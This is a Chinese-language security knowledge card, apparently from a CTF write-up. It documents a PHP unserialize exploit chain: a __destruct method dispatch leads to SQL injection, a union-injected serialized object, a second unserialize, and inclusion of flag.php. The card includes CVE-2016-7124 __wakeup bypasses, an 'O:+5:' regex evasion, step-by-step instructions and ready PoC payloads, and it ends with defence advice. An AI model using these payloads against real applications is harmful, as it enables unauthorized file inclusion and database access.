---
id: web-php-deserialization-destruct-call-user-func-sqli-union-second-unserialize-include
title: '入口类 __destruct 经 call_user_func_array 分发可控 method/args 调 login()：func_get_args 拼 SQL 的注入点用 union 把含文件包含对象的序列化串写进查询结果，二次 unserialize 后 __destruct include；O:+5 同时绕过 __wakeup 与 O:\d: 校验'
type: scenario
domain: web
path: web/php/deserialization
technique: destruct-call-user-func-args-func-get-args-sqli-union-second-unserialize-include
tags:
- php
- deserialization
- pop-chain
- sqli
- union
- wakeup-bypass
- cve-2016-7124
- file-inclusion
- code-audit
- func-get-args
cve:
- CVE-2016-7124
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T13:00:16+08:00'
  notes: 已对照原文与图 10–17 核对；入口类 __destruct/__wakeup、login 的 func_get_args+sprintf、loadData 的 substr/preg_match 校验、包含类 __destruct include 与 IN_FLAG 时序、嵌套 payload 结构均一致；原文类名以占位名替代；已修正 O:+5 说明（+5 为类名长度字段、属性声明数 2>1 跳过 wakeup）
url: /docs/web/php/deserialization/web-php-deserialization-destruct-call-user-func-sqli-union-second-unserialize-include/
draft: false
kb_aliases:
- 二次反序列化 SQL 注入
- union 查询结果当序列化数据
- func_get_args SQL 注入
- call_user_func_array 魔术方法分发
- O:+5 绕过 wakeup
- loadData O:\d: 校验绕过
- __destruct include flag.php
- args 数组 wakeup mysql_escape_string
- IN_FLAG 常量绕过访问控制
---

## 一句话结论

页面把请求参数 `data` 反序列化后，入口类的 `__destruct()` 先 `_conn()` 连库，再对 `$this->method ∈ {login, source}` 执行 `@call_user_func_array(array($this, $this->method), $this->args)`——`method/args` 都来自序列化串。令 `method='login'`、`args=['username'=>SQL 注入串, 'password'=>'234']` 后，`login()` 用 `list($username,$password) = func_get_args();` 把可控 `username` 直接 `sprintf` 进 `SELECT * FROM users WHERE username='%s' AND password='%s'`；用 `union select 1,2,'a:1:{s:2:"xx";O:+5:"<包含类>":2:{s:4:"file";s:8:"flag.php";}}'#` 让查询结果的 `role` 列成为一段序列化串，`login()` 随后 `define('IN_FLAG', TRUE)` 并 `loadData($obj->role)` 二次 `unserialize`，其中的包含类 `__destruct()` 执行 `include $this->file` 包含 flag.php（`IN_FLAG` 已定义）。外层入口对象的 `__wakeup`（对 args 做 mysql_escape_string+strtolower）与内层包含类的 `__wakeup`（重置 file=index.php）都用“声明属性数 > 实际属性数则跳过 __wakeup”绕过；内层用 `O:+5:` 的加号同时躲开 `loadData` 的 `/O:\d:/` 正则。

## 原理

- **入口与第一段反序列化**：请求 `?data=<序列化串>`（GET，需 URL 编码）触发 `unserialize`，入口类对象析构时执行：
  ```php
  function __destruct() {
      $this->_conn();
      if (in_array($this->method, array("login", "source"))) {
          @call_user_func_array(array($this, $this->method), $this->args);
      } else { $this->__die("What do you do?"); }
      $this->_close();
  }
  function __wakeup() {
      foreach($this->args as $k => $v) { $this->args[$k] = strtolower(trim(mysql_escape_string($v))); }
  }
  ```
  `method`、`args` 均为可控成员：调用 `login($username, $password)` 即把 `args` 数组元素传进去。
- **SQL 注入点**：
  ```php
  function login() {
      list($username, $password) = func_get_args();
      $sql = sprintf("SELECT * FROM users WHERE username='%s' AND password='%s'", $username, md5($password));
      $obj = $this->_query($sql);
      if ( $obj != false ) { define('IN_FLAG', TRUE); $this->loadData($obj->role); }
      else { $this->__die("sorry!"); }
  }
  ```
  `$username` 由 `func_get_args()` 取得、完全可控且未转义。`md5($password)` 只影响 password 列，不影响 username 里的 `union select`。
- **Union 构造第二段序列化数据**：`username` 传 `1' union select 1,2,'<serialized>'#`，使结果行的 `role`（第 3 列）等于 `<serialized>`；查询非空即 `define('IN_FLAG', TRUE)`，随后 `loadData($obj->role)` 把它 `unserialize`。
- **loadData 校验绕过**：
  ```php
  function loadData($data) {
      if (substr($data,0,2) !== 'O:' && !preg_match('/O:\d:/', $data)) { return unserialize($data); }
      return [];
  }
  ```
  union 里放的不是裸 `O:...` 对象而是数组包裹 `a:1:{s:2:"xx";O:+5:"<包含类>":2:{...}}`：① 以 `a:` 开头，`substr($data,0,2) !== 'O:'` 成立；② 对象标记写成 `O:+5:`（`5` 是类名长度字段，前面加 `+` 号；PHP 反序列化器按 `strtol` 解析数字可接受前导 `+`），`/O:\d:/` 匹配不到 `O:+` → 通过校验并 `unserialize`。
- **包含类析构 include**：
  ```php
  class FileIncluder {           // 题目中的包含类（类名以占位名代替）
      public $file = 'index.php';
      function __destruct() { if (!empty($this->file)) { include $this->file; } }
      function __wakeup() { $this->file = 'index.php'; }
  }
  ```
  `file=flag.php` 即可包含；flag.php 开头检查 `IN_FLAG` 常量（login() 刚定义过），页面因此直接输出 flag。
- **两处 __wakeup 绕过（CVE-2016-7124）**：
  - 入口类 `__wakeup` 会对 `args` 每个值 `mysql_escape_string` 并 `strtolower`，会把 SQL 注入串的引号转义、字母变小写 → 序列化时声明属性数写 3 而实际只给 2 个（method、args），`3 > 2` 时 PHP（< 7.0.10 等受影响版本）跳过 `__wakeup`；
  - 包含类 `__wakeup` 会把 `file` 重置回 `index.php` → 用 `O:+5:"...":2:{s:4:"file";s:8:"flag.php";}` 声明 2 个属性而实际只给 1 个（file），同样跳过 `__wakeup`，`$file` 保持 `flag.php`。
  - 类名长度字段前加 `+`（`O:+5:`，原题类名 5 字符）PHP 反序列化器可接受，同时正是躲过 `loadData` 正则的原因，一箭双雕。
- **为什么成立**：整条链里每一跳的数据源都是攻击者可控——序列化串控 `method/args` → `func_get_args()` 控 SQL → union 控查询结果 → `loadData` 把查询结果当序列化串 → 嵌套对象 `__destruct` include；而过滤/校验（wakeup 的转义、loadData 的 O: 正则）都依赖可被属性计数技巧绕开的 PHP 解析细节。

## 触发条件

- 存在接受的 `unserialize` 入口（本例 `data` 参数），且某个类的 `__destruct/__wakeup` 能把可控 `method` 放进 `call_user_func_array`（或等价反射调用）。
- 被调方法把可控参数拼进 SQL（`func_get_args()`/`list(...)` 取参 + `sprintf` 拼接），并接收一条非空查询结果。
- 查询结果的一列会被再次 `unserialize`（本例 `loadData($obj->role)`），且该列的校验只做浅层前缀/正则检查。
- 存在 `__destruct` 里 `include $this->file` 之类文件包含 gadget，且目标文件有常量/条件门槛（本例 `IN_FLAG` 由 login() 顺手 define）。
- 运行在受 CVE-2016-7124 影响的 PHP 版本（属性数大于实际个数会跳过 `__wakeup`）且 `O:+N:` 写法可被接受。

## 利用步骤

1. 审源码找反序列化入口与入口类析构：确认 `method` 在允许数组里、`args` 直接作为 `call_user_func_array` 的参数。
2. 确认 `login()` 内 `func_get_args()` → `sprintf` 的 SQL 注入点，以及其后 `loadData($obj->role)` 的二次 `unserialize` 和 `define('IN_FLAG', TRUE)` 的先后顺序。
3. 构造内层包含对象：`O:+5:"<包含类>":2:{s:4:"file";s:8:"flag.php";}`（属性声明数 2 > 实际 1，跳过 wakeup；类名长度字段写成 `+5`——原题类名 5 字符——带加号躲过 `/O:\d:/`，改用占位名/其他类名时数字要按实际类名长度重算）。
4. 用数组包裹它：`a:1:{s:2:"xx";O:+5:"<包含类>":2:{s:4:"file";s:8:"flag.php";}}`（以 `a:` 开头躲过 `substr!=='O:'`）。
5. 写进 username 的 union 查询：`1' union select 1,2,'<第 4 步的串>'#`。注意该 username 作为外层序列化串里的字符串值要标对长度（原文为 `s:81`，类名长度不同需重算）。
6. 外层入口对象：`O:6:"<入口类>":3:{s:6:"method";s:5:"login";s:4:"args";a:2:{s:8:"username";s:81:"<第 5 步>";s:8:"password";s:3:"234";}}`（声明数 3 > 实际 2，跳过入口类 wakeup 的转义）。
7. 通过 GET `data=` 提交时必须 URL 编码：`+` 写成 `%2b`（否则 query 里的 `+` 被解码成空格）、`#` 写成 `%23`，其余引号/方括号/花括号按 URL 编码。
8. 发送后入口类析构触发登录查询，union 行使 `define('IN_FLAG')` 生效并二次反序列化，包含类析构 include flag.php 输出 flag。

## PoC

外层（`data=` 的值，已做 URL 相关编码；`<入口类>`/`<包含类>` 为题目实际类名占位）：

```text
O:6:"<入口类>":3:{s:6:"method";s:5:"login";s:4:"args";a:2:{s:8:"username";s:81:"1' union select 1,2,'a:1:{s:2:"xx";O:%2b5:"<包含类>":2:{s:4:"file";s:8:"flag.php";}}'%23";s:8:"password";s:3:"234";}}
```

（原样放在 URL query 时，`%2b` 被解码为 `+`、`%23` 被解码为 `#`；`s:81` 的长度按实际类名重算。）

另一答案（把入口对象挂在包含类的属性上，用 `or '1'--+` 代替 union，原文未展开细节）：

```text
O:5:"<包含类>":3:{s:4:"file";s:8:"flag.php";s:2:"ff";O:6:"<入口类>":5:{s:6:"method";s:5:"login";s:4:"args";a:2:{i:0;s:12:"1' or '1'--+";i:1;s:3:"111";}s:4:"conn";N;}}
```

## 变体与关联

- 关键原语拆解：① `call_user_func_array(array($this,$method), $args)` + 可控成员 → 任意同类方法/参数调用；② `func_get_args()` 取参拼 SQL；③ union 让查询结果变成攻击者指定的序列化串（“二次反序列化”）；④ `a:1:{...}` 数组包裹绕过 `substr === 'O:'`，类名长度字段写成 `O:+5`（`+` 号前缀）绕过 `/O:\d:/` 校验；⑤ 属性声明数 > 实际属性数（外层 3>2、内层 2>1）跳过 `__wakeup`（CVE-2016-7124）。
- 与通用卡 `web-php-deserialization-wakeup-property-count-bypass` 的区别：那张卡只讲 `__wakeup` 属性计数绕过的机制与版本；本卡是一条完整利用链（反序列化入口 → call_user_func_array 分发 → func_get_args SQL 注入 → union 二次反序列化 → __destruct include），并额外用 `+` 号躲前缀/正则校验。
- `IN_FLAG` 常量属于“登录成功才定义”的访问控制：文件包含 gadget 包含 flag.php 时恰好在 `define('IN_FLAG', TRUE)` 之后执行，使 include 通过门槛。
- 若无 union 位置，可考虑其它能控制查询结果列的方法（如 `source` 方法、报错注入不行因需返回字符串）。

## 检测与防御

- 不要反序列化用户可控数据；必须反序列化时用 `json_decode` 或白名单 `allowed_classes`。
- 魔术方法不要直接 `call_user_func_array` 用户可控的成员方法/参数；`__destruct` 里的 `include $this->file` 应对 file 做白名单。
- SQL 用预处理语句，不拼接 `func_get_args()` 的原始值；查询结果不要直接 `unserialize`。
- 升级 PHP 到修复 CVE-2016-7124 的版本（属性数大于实际时也会执行 `__wakeup`），并在 `unserialize` 前做严格的格式校验（不能只查 `O:\d:`）。
- 审计特征：`__destruct` + `call_user_func_array(array($this,$this->xxx), $this->yyy)`、`unserialize($row['...'])`、`/O:\d:/` 这类半吊子正则。
